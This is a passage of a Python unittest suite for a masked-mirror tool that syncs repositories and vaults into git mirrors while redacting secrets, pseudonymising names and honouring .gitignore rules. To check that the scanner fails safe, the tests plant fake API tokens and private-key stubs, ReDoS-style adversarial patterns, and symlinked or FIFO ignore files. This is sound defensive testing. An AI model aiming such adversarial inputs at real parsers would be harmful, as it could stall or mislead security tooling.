            fp_vault_true = masked_mirror._compute_policy_fingerprint(vault_cfg, newmean_pii_enabled=True)
            fp_vault_false = masked_mirror._compute_policy_fingerprint(vault_cfg, newmean_pii_enabled=False)
            self.assertEqual(fp_vault_omitted, fp_vault_true)
            self.assertNotEqual(fp_vault_true, fp_vault_false)

            fp_code_omitted = masked_mirror._compute_policy_fingerprint(code_cfg)
            fp_code_true = masked_mirror._compute_policy_fingerprint(code_cfg, newmean_pii_enabled=True)
            fp_code_false = masked_mirror._compute_policy_fingerprint(code_cfg, newmean_pii_enabled=False)
            self.assertEqual(fp_code_omitted, fp_code_true)
            self.assertEqual(fp_code_true, fp_code_false)

            with self.assertRaises(ContractValidationError):
                masked_mirror._compute_policy_fingerprint(vault_cfg, newmean_pii_enabled="false")  # type: ignore[arg-type]

            with mock.patch.dict(sys.modules, {"newmean_pii": fake_mod}):
                # 1. Initial sync with newmean_pii_enabled=False leaves the stubbed entity plaintext.
                res_off = sync_project_mirror(vault_cfg, max_parallel_workers=1, newmean_pii_enabled=False)
                self.assertEqual(res_off.blocked_files, ())
                self.assertEqual(res_off.synced_files, 1)

                store_off = ProjectPseudonymStore.load(vault_cfg.state_dir, project_id=vault_cfg.project_id)
                self.assertEqual(store_off.policy_fingerprint, fp_vault_false)
                mir_rel = store_off.real_relpath_to_mirror_relpath["memo.md"]
                mir_text_off = (vault_cfg.mirror_root / mir_rel).read_text(encoding="utf-8")
                self.assertIn(sentinel_entity, mir_text_off)

                git_log_off = subprocess.run(
                    ["git", "-C", str(vault_cfg.mirror_root), "log", "--all", "-p"],
                    capture_output=True,
                    text=True,
                    check=True,
                ).stdout
                self.assertIn(sentinel_entity, git_log_off)

                # 2. Toggle False -> True without force_full=True: policy_fingerprint changes,
                # unchanged file is re-masked, and prior unmasked mirror .git history is purged.
                res_on = sync_project_mirror(vault_cfg, max_parallel_workers=1, newmean_pii_enabled=True)
                self.assertEqual(res_on.blocked_files, ())
                self.assertEqual(res_on.synced_files, 1)
                self.assertEqual(res_on.unchanged_files, 0)
                self.assertTrue(
                    any("policy changed" in w.lower() for w in res_on.warnings),
                    f"Expected policy change warning, got: {res_on.warnings}",
                )

                store_on = ProjectPseudonymStore.load(vault_cfg.state_dir, project_id=vault_cfg.project_id)
                self.assertEqual(store_on.policy_fingerprint, fp_vault_true)
                self.assertNotEqual(store_on.policy_fingerprint, store_off.policy_fingerprint)
                mir_rel_on = store_on.real_relpath_to_mirror_relpath["memo.md"]
                mir_text_on = (vault_cfg.mirror_root / mir_rel_on).read_text(encoding="utf-8")
                self.assertNotIn(sentinel_entity, mir_text_on)
                self.assertRegex(mir_text_on, r"<<ORG_[0-9a-f]+_\d+>>")

                git_log_on = subprocess.run(
                    ["git", "-C", str(vault_cfg.mirror_root), "log", "--all", "-p"],
                    capture_output=True,
                    text=True,
                    check=True,
                ).stdout
                self.assertNotIn(sentinel_entity, git_log_on)
                commit_count_on = subprocess.run(
                    ["git", "-C", str(vault_cfg.mirror_root), "rev-list", "--all", "--count"],
                    capture_output=True,
                    text=True,
                    check=True,
                ).stdout.strip()
                self.assertEqual(commit_count_on, "1")

                # 3. Toggle True -> False without force_full=True: policy_fingerprint changes again,
                # unchanged file is rebuilt, and git history is reset.
                res_off_again = sync_project_mirror(vault_cfg, max_parallel_workers=1, newmean_pii_enabled=False)
                self.assertEqual(res_off_again.blocked_files, ())
                self.assertEqual(res_off_again.synced_files, 1)
                self.assertEqual(res_off_again.unchanged_files, 0)
                self.assertTrue(
                    any("policy changed" in w.lower() for w in res_off_again.warnings),
                    f"Expected policy change warning, got: {res_off_again.warnings}",
                )

                store_off_again = ProjectPseudonymStore.load(vault_cfg.state_dir, project_id=vault_cfg.project_id)
                self.assertEqual(store_off_again.policy_fingerprint, fp_vault_false)
                self.assertNotEqual(store_off_again.policy_fingerprint, store_on.policy_fingerprint)
                commit_count_off_again = subprocess.run(
                    ["git", "-C", str(vault_cfg.mirror_root), "rev-list", "--all", "--count"],
                    capture_output=True,
                    text=True,
                    check=True,
                ).stdout.strip()
                self.assertEqual(commit_count_off_again, "1")


class CodeProfileGitignoreTests(unittest.TestCase):
    """Verify safe, stdlib-only `.gitignore` filtering for `code`-profile Masked Mirrors."""

    def test_code_profile_skips_gitignored_dirs_and_files_without_descending(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-gitignore-code-") as td:
            root = Path(td).resolve()
            src = root / "repo"
            mir = root / "mirror"
            state = root / "state"
            src.mkdir()

            # Root .git/info/exclude (regular .git dir, non-symlink).
            (src / ".git" / "info").mkdir(parents=True)
            (src / ".git" / "info" / "exclude").write_text(
                "# Local exclude rules\nlocal-exclude/\n*.scratch\n",
                encoding="utf-8",
            )

            # Root .gitignore covering dir-only, anchored, unanchored, globstar, escapes, trailing spaces.
            (src / ".gitignore").write_text(
                "\ufeff# Root gitignore\n"
                "\n"
                ".runtime/   \n"
                ".profile/\n"
                "out/\n"
                "**/generated/**\n"
                "*.tsbuildinfo\n"
                "/local-cache/\n"
                "apps/web/dist\n"
                "research/macro/**/*.txt\n"
                "\\#hash-ignored.txt\n"
                "\\!bang-ignored.txt\n"
                "trailing\\ \n",
                encoding="utf-8",
            )

            # Ignored directories & files that MUST be skipped / pruned.
            (src / ".runtime" / "nested").mkdir(parents=True)
            (src / ".runtime" / "state.json").write_text('{"ok": true}\n', encoding="utf-8")
            (src / ".runtime" / "nested" / "deep.txt").write_text("runtime\n", encoding="utf-8")
            (src / ".profile" / "browser").mkdir(parents=True)
            (src / ".profile" / "browser" / "prefs.json").write_text("{}\n", encoding="utf-8")
            (src / "out").mkdir()
            (src / "out" / "bundle.js").write_text("console.log(1);\n", encoding="utf-8")
            (src / "pkg" / "out").mkdir(parents=True)
            (src / "pkg" / "out" / "sub.js").write_text("console.log(2);\n", encoding="utf-8")
            (src / "pkg" / "generated" / "deep").mkdir(parents=True)
            (src / "pkg" / "generated" / "gen.ts").write_text("export const x = 1;\n", encoding="utf-8")
            (src / "pkg" / "generated" / "deep" / "more.ts").write_text("export const y = 2;\n", encoding="utf-8")
            (src / "tsconfig.tsbuildinfo").write_text("{}\n", encoding="utf-8")
            (src / "pkg" / "tsconfig.tsbuildinfo").write_text("{}\n", encoding="utf-8")
            (src / "local-cache").mkdir()
            (src / "local-cache" / "cached.txt").write_text("cached\n", encoding="utf-8")
            (src / "apps" / "web" / "dist").mkdir(parents=True)
            (src / "apps" / "web" / "dist" / "index.js").write_text("export {};\n", encoding="utf-8")
            (src / "research" / "macro" / "2026").mkdir(parents=True)
            (src / "research" / "macro" / "top.txt").write_text("ignored\n", encoding="utf-8")
            (src / "research" / "macro" / "2026" / "nested.txt").write_text("ignored\n", encoding="utf-8")
            (src / "local-exclude").mkdir()
            (src / "local-exclude" / "secret.txt").write_text("excluded\n", encoding="utf-8")
            (src / "temp.scratch").write_text("scratch\n", encoding="utf-8")
            (src / "#hash-ignored.txt").write_text("hash\n", encoding="utf-8")
            (src / "!bang-ignored.txt").write_text("bang\n", encoding="utf-8")
            (src / "trailing ").write_text("space\n", encoding="utf-8")

            # Nested sub/.gitignore scoped strictly to `sub/`.
            (src / "sub" / "build-sim").mkdir(parents=True)
            (src / "sub" / "build-sim" / "sim.py").write_text("x = 1\n", encoding="utf-8")
            (src / "sub" / "sub-only-cache").mkdir(parents=True)
            (src / "sub" / "sub-only-cache" / "drop.py").write_text("x = 2\n", encoding="utf-8")
            (src / "sub" / "deep" / "sub-only-cache").mkdir(parents=True)
            (src / "sub" / "deep" / "sub-only-cache" / "kept.py").write_text("x = 3\n", encoding="utf-8")
            (src / "sub" / "notes.draft").write_text("draft\n", encoding="utf-8")
            (src / "sub" / ".gitignore").write_text(
                "build-sim/\n/sub-only-cache/\n*.draft\n",
                encoding="utf-8",
            )
            (src / "sub" / "keep.py").write_text("def keep(): return 1\n", encoding="utf-8")

            # Unignored tracked files & sibling paths unaffected by anchored/nested rules.
            (src / "src").mkdir()
            (src / "src" / "app.py").write_text("def main(): return 'ok'\n", encoding="utf-8")
            (src / "sub" / "local-cache").mkdir(parents=True)
            (src / "sub" / "local-cache" / "kept.py").write_text("k = 1\n", encoding="utf-8")
            (src / "other" / "build-sim").mkdir(parents=True)
            (src / "other" / "build-sim" / "kept.py").write_text("k = 2\n", encoding="utf-8")
            (src / "other" / "ok.draft").write_text("kept draft outside sub\n", encoding="utf-8")
            (src / "apps" / "api" / "dist").mkdir(parents=True)
            (src / "apps" / "api" / "dist" / "kept.py").write_text("k = 3\n", encoding="utf-8")
            (src / "research" / "macro" / "keep.md").write_text("# Macro\n", encoding="utf-8")

            # Direct backward-compatibility check: `_discover_source_files` defaults to respect_gitignore=False.
            raw_discovered, _ = masked_mirror._discover_source_files(src)
            raw_rels = {rel for rel, _, _ in raw_discovered}
            self.assertIn(".runtime/state.json", raw_rels)
            self.assertIn("tsconfig.tsbuildinfo", raw_rels)

            # Track every directory passed to os.scandir during `code` profile sync.
            scanned_dirs: list[Path] = []
            real_scandir = os.scandir

            def _tracking_scandir(path="."):
                scanned_dirs.append(Path(path).resolve())
                return real_scandir(path)

            cfg = ProjectMirrorConfig(
                project_id="code-gitignore-demo",
                source_root=src,
                mirror_root=mir,
                state_dir=state,
                profile="code",
                seed_entities=False,
            )
            with mock.patch("os.scandir", side_effect=_tracking_scandir):
                res = sync_project_mirror(cfg, max_parallel_workers=1)

            self.assertTrue(res.committed)
            self.assertEqual(res.blocked_files, ())

            # Ignored directories MUST NOT be descended into (O(1) pruning).
            for pruned_dir in (
                src / ".runtime",
                src / ".profile",
                src / "out",
                src / "pkg" / "out",
                src / "local-cache",
                src / "apps" / "web" / "dist",
                src / "sub" / "build-sim",
                src / "sub" / "sub-only-cache",
                src / "local-exclude",
                src / "pkg" / "generated" / "deep",
            ):
                self.assertNotIn(
                    pruned_dir.resolve(),
                    scanned_dirs,
                    f"os.scandir should not have descended into gitignored dir {pruned_dir}",
                )

            # Ignored files MUST NOT appear in the mirror.
            for ignored_rel in (
                ".runtime/state.json",
                ".runtime/nested/deep.txt",
                ".profile/browser/prefs.json",
                "out/bundle.js",
                "pkg/out/sub.js",
                "pkg/generated/gen.ts",
                "pkg/generated/deep/more.ts",
                "tsconfig.tsbuildinfo",
                "pkg/tsconfig.tsbuildinfo",
                "local-cache/cached.txt",
                "apps/web/dist/index.js",
                "research/macro/top.txt",
                "research/macro/2026/nested.txt",
                "local-exclude/secret.txt",
                "temp.scratch",
                "#hash-ignored.txt",
                "!bang-ignored.txt",
                "trailing ",
                "sub/build-sim/sim.py",
                "sub/sub-only-cache/drop.py",
                "sub/notes.draft",
            ):
                self.assertFalse(
                    (mir / ignored_rel).exists(),
                    f"Gitignored file should not exist in mirror: {ignored_rel}",
                )

            # Unignored tracked files MUST appear in the mirror.
            for expected_rel in (
                ".gitignore",
                "src/app.py",
                "sub/.gitignore",
                "sub/keep.py",
                "sub/local-cache/kept.py",
                "sub/deep/sub-only-cache/kept.py",
                "other/build-sim/kept.py",
                "other/ok.draft",
                "apps/api/dist/kept.py",
                "research/macro/keep.md",
            ):
                self.assertTrue(
                    (mir / expected_rel).is_file(),
                    f"Tracked file missing from code mirror: {expected_rel}",
                )

    def test_gitignore_negation_semantics_and_security_invariants(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-gitignore-neg-") as td:
            root = Path(td).resolve()
            src = root / "repo"
            mir = root / "mirror"
            state = root / "state"
            src.mkdir()

            (src / ".git" / "info").mkdir(parents=True)
            (src / ".git" / "info" / "exclude").write_text("*.tmp\n", encoding="utf-8")

            # Attempt negations for regular files, ignored parents, _ALWAYS_SKIP_DIRS, and secret files.
            (src / ".gitignore").write_text(
                "*.log\n"
                "!important.log\n"
                "ignored_dir/\n"
                "!ignored_dir/rescue.txt\n"
                "partial/*\n"
                "!partial/keep.txt\n"
                "!keep.tmp\n"
                "!.git\n"
                "!.git/\n"
                "!node_modules\n"
                "!node_modules/\n"
                "!.venv/\n"
                "!.env\n"
                "!.env.local\n"
                "!cert.pem\n"
                "!blocked_extra.txt\n",
                encoding="utf-8",
            )

            # Non-ignored dir negation (`*.log` + `!important.log`).
            (src / "debug.log").write_text("debug line\n", encoding="utf-8")
            (src / "important.log").write_text(
                f"status=ok token={'sk' + '-proj-GitignoreHardFloorSecret123456'}\n",
                encoding="utf-8",
            )
            (src / "sub").mkdir()
            (src / "sub" / "important.log").write_text("nested important\n", encoding="utf-8")
            (src / "sub" / "other.log").write_text("nested debug\n", encoding="utf-8")

            # Negation inside already-ignored parent dir MUST NOT re-include it.
            (src / "ignored_dir").mkdir()
            (src / "ignored_dir" / "rescue.txt").write_text("must stay ignored\n", encoding="utf-8")

            # Non-ignored parent dir with `partial/*` + `!partial/keep.txt` DOES allow re-inclusion.
            (src / "partial").mkdir()
            (src / "partial" / "drop.txt").write_text("drop\n", encoding="utf-8")
            (src / "partial" / "keep.txt").write_text("keep\n", encoding="utf-8")

            # Root .gitignore negation overrides .git/info/exclude.
            (src / "keep.tmp").write_text("kept tmp\n", encoding="utf-8")
            (src / "drop.tmp").write_text("dropped tmp\n", encoding="utf-8")

            # Always-skipped dirs and files MUST remain skipped despite negations.
            (src / ".git" / "config").write_text("[core]\n", encoding="utf-8")
            (src / "node_modules" / "pkg").mkdir(parents=True)
            (src / "node_modules" / "pkg" / "index.js").write_text("module.exports = 1;\n", encoding="utf-8")
            (src / ".venv").mkdir()
            (src / ".venv" / "pyvenv.cfg").write_text("home = /usr/bin\n", encoding="utf-8")
            (src / ".env").write_text("API_KEY=secret1234567890\n", encoding="utf-8")
            (src / ".env.local").write_text("SECRET=secret1234567890\n", encoding="utf-8")
            (src / "cert.pem").write_text("-----BEGIN PRIVATE KEY-----\nX\n-----END PRIVATE KEY-----\n", encoding="utf-8")
            (src / "blocked_extra.txt").write_text("excluded by extra_exclude_globs\n", encoding="utf-8")

            scanned_dirs: list[Path] = []
            real_scandir = os.scandir

            def _tracking_scandir(path="."):
                scanned_dirs.append(Path(path).resolve())
                return real_scandir(path)

            cfg = ProjectMirrorConfig(
                project_id="code-gitignore-neg",
                source_root=src,
                mirror_root=mir,
                state_dir=state,
                profile="code",
                extra_exclude_globs=("blocked_extra.txt",),
                seed_entities=False,
            )
            with mock.patch("os.scandir", side_effect=_tracking_scandir):
                res = sync_project_mirror(cfg, max_parallel_workers=1)

            self.assertTrue(res.committed)
            self.assertNotIn((src / "ignored_dir").resolve(), scanned_dirs)
            self.assertNotIn((src / "node_modules").resolve(), scanned_dirs)
            self.assertNotIn((src / ".venv").resolve(), scanned_dirs)

            # Valid negations succeed.
            self.assertTrue((mir / "important.log").is_file())
            self.assertTrue((mir / "sub" / "important.log").is_file())
            self.assertTrue((mir / "partial" / "keep.txt").is_file())
            self.assertTrue((mir / "keep.tmp").is_file())

            # Hard Safety Floor still strips secrets from re-included files.
            imp_text = (mir / "important.log").read_text(encoding="utf-8")
            self.assertNotIn("GitignoreHardFloorSecret123456", imp_text)
            self.assertIn("[SECRET_REDACTED]", imp_text)

            # Excluded files & security-protected dirs/files remain absent.
            for absent_rel in (
                "debug.log",
                "sub/other.log",
                "ignored_dir/rescue.txt",
                "partial/drop.txt",
                "drop.tmp",
                "node_modules/pkg/index.js",
                ".venv/pyvenv.cfg",
                ".env",
                ".env.local",
                "cert.pem",
                "blocked_extra.txt",
            ):
                self.assertFalse((mir / absent_rel).exists(), f"{absent_rel} must not be mirrored")

    def test_gitignore_symlink_fifo_oversized_and_redos_fail_safe(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-gitignore-safe-") as td:
            root = Path(td).resolve()

            # 1. Symlinked `.gitignore` and symlinked `.git/info/exclude` MUST NOT be followed.
            src_sym = root / "repo_sym"
            src_sym.mkdir()
            outside_gi = root / "outside_gitignore"
            outside_gi.write_text("*.py\n", encoding="utf-8")
            os.symlink(outside_gi, src_sym / ".gitignore")
            (src_sym / ".git" / "info").mkdir(parents=True)
            os.symlink(outside_gi, src_sym / ".git" / "info" / "exclude")
            (src_sym / "app.py").write_text("print('alive')\n", encoding="utf-8")

            discovered_sym, _ = masked_mirror._discover_source_files(src_sym, respect_gitignore=True)
            rels_sym = {rel for rel, _, _ in discovered_sym}
            self.assertEqual(rels_sym, {"app.py"})

            # 2. Worktree-style regular `.git` file (`gitdir: ...`) does not crash or follow pointer.
            ext_git = root / "ext_gitdir"
            (ext_git / "info").mkdir(parents=True)
            (ext_git / "info" / "exclude").write_text("*.py\n", encoding="utf-8")
            src_wt = root / "repo_wt"
            src_wt.mkdir()
            (src_wt / ".git").write_text(f"gitdir: {ext_git}\n", encoding="utf-8")
            (src_wt / "main.py").write_text("x = 1\n", encoding="utf-8")
            discovered_wt, _ = masked_mirror._discover_source_files(src_wt, respect_gitignore=True)
            self.assertIn("main.py", {rel for rel, _, _ in discovered_wt})

            # 3. Oversized `.gitignore` (> 64 KiB) is safely skipped without crashing.
            src_big = root / "repo_big"
            src_big.mkdir()
            (src_big / ".gitignore").write_text("*.py\n" + ("# pad\n" * 12000), encoding="utf-8")
            self.assertGreater((src_big / ".gitignore").stat().st_size, 65_536)
            (src_big / "kept.py").write_text("y = 2\n", encoding="utf-8")
            discovered_big, _ = masked_mirror._discover_source_files(src_big, respect_gitignore=True)
            self.assertIn("kept.py", {rel for rel, _, _ in discovered_big})

            # 4. FIFO `.gitignore` must not block/hang (O_NONBLOCK + S_ISREG check).
            if hasattr(os, "mkfifo"):
                src_fifo = root / "repo_fifo"
                src_fifo.mkdir()
                os.mkfifo(src_fifo / ".gitignore")
                (src_fifo / "ok.py").write_text("z = 3\n", encoding="utf-8")
                t0 = time.monotonic()
                discovered_fifo, _ = masked_mirror._discover_source_files(src_fifo, respect_gitignore=True)
                self.assertLess(time.monotonic() - t0, 2.0)
                self.assertEqual({rel for rel, _, _ in discovered_fifo}, {"ok.py"})

            # 5. Adversarial ReDoS-style patterns and character-class edge cases run in linear time.
            adv_text = (
                "a*a*a*a*a*a*a*a*a*a*a*a*a*a*a*a*a*a*a*a*b\n"
                "**/a/**/a/**/a/**/a/**/a/**/a/**/b\n"
                "item_[0-9]?.txt\n"
                "non_[!a-z].txt\n"
                "unclosed_[abc.txt\n"
                "**/cache\n"
            )
            adv_rules = masked_mirror._parse_gitignore_rules(adv_text)
            self.assertTrue(masked_mirror._is_gitignored(("item_7x.txt",), is_dir=False, rules=adv_rules))
            self.assertFalse(masked_mirror._is_gitignored(("item_ax.txt",), is_dir=False, rules=adv_rules))
            self.assertTrue(masked_mirror._is_gitignored(("non_9.txt",), is_dir=False, rules=adv_rules))
            self.assertFalse(masked_mirror._is_gitignored(("non_m.txt",), is_dir=False, rules=adv_rules))
            self.assertTrue(masked_mirror._is_gitignored(("unclosed_[abc.txt",), is_dir=False, rules=adv_rules))
            self.assertTrue(masked_mirror._is_gitignored(("cache",), is_dir=True, rules=adv_rules))
            self.assertTrue(masked_mirror._is_gitignored(("a", "b", "cache"), is_dir=True, rules=adv_rules))
            t0 = time.monotonic()
            for _ in range(100):
                self.assertFalse(
                    masked_mirror._is_gitignored(("a" * 80,), is_dir=False, rules=adv_rules)
                )
                self.assertFalse(
                    masked_mirror._is_gitignored(tuple(["a"] * 24 + ["c"]), is_dir=False, rules=adv_rules)
                )
            self.assertLess(time.monotonic() - t0, 1.0)

    def test_vault_profile_ignores_gitignore(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-gitignore-vault-") as td:
            root = Path(td).resolve()
            src = root / "vault"
            mir = root / "mirror"
            state = root / "state"
            src.mkdir()

            (src / ".gitignore").write_text(
                ".runtime/\nnotes/\n*.md\n",
                encoding="utf-8",
            )
            (src / ".runtime").mkdir()
            (src / ".runtime" / "info.md").write_text(
                "Contact: Nora Lindqvist (nora@meridian.example).\n",
                encoding="utf-8",
            )
            (src / "notes").mkdir()
            (src / "notes" / "plan.md").write_text(
                "Meeting with Nora Lindqvist.\n",
                encoding="utf-8",
            )
            (src / "health").mkdir()
            (src / "health" / "labs.md").write_text(
                "HbA1c 6.4% ferritin 24 ng/mL.\n",
                encoding="utf-8",
            )

            cfg = ProjectMirrorConfig(
                project_id="vault-ignores-gitignore",
                source_root=src,
                mirror_root=mir,
                state_dir=state,
                profile="vault",
                exclude_strict=True,
                seed_entities=False,
            )
            res = sync_project_mirror(cfg, max_parallel_workers=1)
            self.assertTrue(res.committed)
            self.assertEqual(res.strict_excluded_count, 1)

            # All vault files listed in `.gitignore` are STILL discovered, masked, and classified!
            self.assertTrue((mir / ".runtime" / "info.md").is_file())
            self.assertTrue((mir / "notes" / "plan.md").is_file())
            self.assertEqual((mir / "health" / "labs.md").read_text(encoding="utf-8"), cfg.strict_stub_text)
            plan_text = (mir / "notes" / "plan.md").read_text(encoding="utf-8")
            self.assertNotIn("Nora Lindqvist", plan_text)
            self.assertIn("<<PERSON_", plan_text)

    def test_code_profile_incremental_resync_removes_newly_gitignored_files(self) -> None:
        with tempfile.TemporaryDirectory(prefix="mir-gitignore-inc-") as td:
            root = Path(td).resolve()
            src = root / "repo"
            mir = root / "mirror"
            state = root / "state"
            (src / "src").mkdir(parents=True)
            (src / "scratch_out" / "nested").mkdir(parents=True)

            (src / ".gitignore").write_text("*.log\n", encoding="utf-8")
            (src / "src" / "app.py").write_text("def run(): return 42\n", encoding="utf-8")
            (src / "scratch_out" / "a.py").write_text("a = 1\n", encoding="utf-8")
            (src / "scratch_out" / "nested" / "b.py").write_text("b = 2\n", encoding="utf-8")
            (src / "tsconfig.tsbuildinfo").write_text("{}\n", encoding="utf-8")

            cfg = ProjectMirrorConfig(
                project_id="code-gitignore-inc",
                source_root=src,
                mirror_root=mir,
                state_dir=state,
                profile="code",
                seed_entities=False,
            )

            res1 = sync_project_mirror(cfg, max_parallel_workers=1)
            self.assertTrue(res1.committed)
            self.assertTrue((mir / "scratch_out" / "a.py").is_file())
            self.assertTrue((mir / "scratch_out" / "nested" / "b.py").is_file())
            self.assertTrue((mir / "tsconfig.tsbuildinfo").is_file())

            # Now add `scratch_out/` and `*.tsbuildinfo` to `.gitignore` and run incremental re-sync.
            (src / ".gitignore").write_text("*.log\nscratch_out/\n*.tsbuildinfo\n", encoding="utf-8")
            res2 = sync_project_mirror(cfg, max_parallel_workers=1)
            self.assertTrue(res2.committed)
            self.assertEqual(res2.deleted_files, 3)
            self.assertGreaterEqual(res2.unchanged_files, 1)

            # Newly ignored files must be removed from mirror worktree, manifest, and git index.
            self.assertFalse((mir / "scratch_out" / "a.py").exists())
            self.assertFalse((mir / "scratch_out" / "nested" / "b.py").exists())
            self.assertFalse((mir / "scratch_out").exists())
            self.assertFalse((mir / "tsconfig.tsbuildinfo").exists())
            self.assertTrue((mir / "src" / "app.py").is_file())

            store = ProjectPseudonymStore.load(state, project_id=cfg.project_id)
            self.assertNotIn("scratch_out/a.py", store.file_manifest)
            self.assertNotIn("scratch_out/nested/b.py", store.file_manifest)
            self.assertNotIn("tsconfig.tsbuildinfo", store.file_manifest)
            self.assertIn("src/app.py", store.file_manifest)

            tracked = set(
                subprocess.run(
                    ["git", "-C", str(mir), "ls-files"],
                    capture_output=True,
                    text=True,
                    check=True,
                ).stdout.splitlines()
            )
            self.assertEqual(tracked, {".gitignore", "src/app.py"})

    def test_is_store_encrypted_detects_plaintext_encrypted_and_fallback_files(self) -> None:
        with tempfile.TemporaryDirectory(prefix="is-store-enc-") as td:
            root = Path(td).resolve()

            # 1. Plaintext store -> False
            plain_dir = root / "plain_state"
            plain_dir.mkdir()
            plain_store = ProjectPseudonymStore(plain_dir, "plain-proj")
            plain_store.save()
            self.assertFalse(ProjectPseudonymStore.is_store_encrypted(plain_dir, "plain-proj"))

            # 2. Manifest marking encrypted=True -> True
            from gateway.core.masked_mirror import MIRROR_MANIFEST_SCHEMA_VERSION

            enc_dir = root / "enc_state"
            enc_dir.mkdir()
            (enc_dir / ProjectPseudonymStore.MANIFEST_FILENAME).write_text(
                json.dumps(
                    {
                        "schema_version": MIRROR_MANIFEST_SCHEMA_VERSION,
                        "project_id": "enc-proj",
                        "encrypted": True,
                        "tracked_files_count": 0,
                        "strict_excluded_count": 0,
                    }
                ),
                encoding="utf-8",
            )
            self.assertTrue(ProjectPseudonymStore.is_store_encrypted(enc_dir, "enc-proj"))

            # 3. Fallback when manifest is missing but regular pseudonym_map.enc exists -> True
            orphan_enc_dir = root / "orphan_enc"
            orphan_enc_dir.mkdir()
            (orphan_enc_dir / ProjectPseudonymStore.ENCRYPTED_FILENAME).write_bytes(b"ciphertext")
            self.assertTrue(ProjectPseudonymStore.is_store_encrypted(orphan_enc_dir, "orphan-proj"))

            # 4. Symlinked pseudonym_map.enc without manifest -> False (fail-closed symlink check)
            sym_dir = root / "sym_enc"
            sym_dir.mkdir()
            target = root / "dummy.enc"
            target.write_bytes(b"ciphertext")
            (sym_dir / ProjectPseudonymStore.ENCRYPTED_FILENAME).symlink_to(target)
            self.assertFalse(ProjectPseudonymStore.is_store_encrypted(sym_dir, "sym-proj"))

            # 5. Empty dir -> False
            empty_dir = root / "empty_state"
            empty_dir.mkdir()
            self.assertFalse(ProjectPseudonymStore.is_store_encrypted(empty_dir, "empty-proj"))


if __name__ == "__main__":
    unittest.main()
